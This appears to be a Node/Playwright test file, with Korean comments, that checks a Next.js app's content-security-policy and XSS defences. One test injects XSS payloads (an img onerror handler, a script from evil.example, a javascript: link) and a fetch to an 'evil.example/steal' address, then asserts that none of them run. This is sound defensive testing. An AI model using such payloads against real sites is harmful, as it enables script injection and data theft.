// 정식 앱(app/, Next.js)의 XSS 방어 점검. 먼저 app에서 npm ci && npm run build 를 해 두고 실행: node --test tests/xss-app.test.cjs
const { test, before, after } = require("node:test");
const assert = require("node:assert/strict");
const path = require("node:path");
const { spawn } = require("node:child_process");
const { chromium } = require("playwright");

const PORT = 3917, URL_ = `http://127.0.0.1:${PORT}/`;
let server, browser;
before(async () => {
  server = spawn(process.execPath, ["node_modules/next/dist/bin/next", "start", "-p", String(PORT)], { cwd: path.join(__dirname, "../app"), stdio: "ignore" });
  for (let i = 0; i < 60; i++) { if (await fetch(URL_).then((r) => r.ok, () => false)) break; await new Promise((r) => setTimeout(r, 500)); }
  browser = await chromium.launch();
});
after(async () => { await browser?.close(); server?.kill(); });

const nonceOf = (r) => /'nonce-([^']+)'/.exec(r.headers.get("content-security-policy") ?? "")?.[1];

test("화면마다 새 nonce가 든 CSP와 보안 헤더를 보내요", async () => {
  const [a, b] = await Promise.all([fetch(URL_), fetch(URL_)]);
  assert.ok(nonceOf(a));
  assert.notEqual(nonceOf(a), nonceOf(b));
  assert.doesNotMatch(/script-src[^;]*/.exec(a.headers.get("content-security-policy"))[0], /unsafe/);
  assert.match(a.headers.get("content-security-policy"), /frame-ancestors 'none'/);
  for (const u of ["", "sw.js", "api/centers"]) assert.equal((await fetch(URL_ + u)).headers.get("x-content-type-options"), "nosniff", u);
});

test("앱은 정상으로 움직이고, 끼워 넣은 스크립트는 실행되지 않아요", async () => {
  const page = await browser.newPage();
  const violations = [], errors = [], evil = [];
  await page.exposeFunction("__violation", (v) => { violations.push(v); });
  await page.addInitScript(() => document.addEventListener("securitypolicyviolation", (e) => window.__violation(`${e.effectiveDirective} ${e.blockedURI}`)));
  page.on("pageerror", (e) => errors.push(e.message));
  await page.route("https://evil.example/**", (r) => { evil.push(r.request().url()); return r.fulfill({ contentType: "text/javascript", body: "window.__xss=1" }); });
  await page.goto(URL_, { waitUntil: "networkidle" });
  const before_ = await page.locator("body").innerText();
  await page.locator("main button").first().click();
  await page.waitForFunction((t) => document.body.innerText !== t, before_); // 버튼이 움직이면 React가 살아 있는 것
  assert.deepEqual(violations, []);
  assert.deepEqual(errors, []);
  await page.evaluate(() => {
    const d = document.createElement("div");
    d.innerHTML = `<img src="x" onerror="window.__xss=1"><script src="https://evil.example/b.js"></script>`;
    document.body.append(d);
    const f = document.createElement("a"); f.href = "javascript:window.__xss=1"; document.body.append(f); f.click();
    return fetch("https://evil.example/steal").catch(() => {});
  });
  await page.waitForTimeout(400);
  assert.equal(await page.evaluate(() => window.__xss), undefined);
  assert.deepEqual(evil, []);
});

test("오프라인 안내 화면의 다시 시도 버튼은 그대로 돼요", async () => {
  const page = await browser.newPage();
  await page.goto(URL_ + "offline.html");
  await Promise.all([page.waitForEvent("load"), page.click("button")]);
});
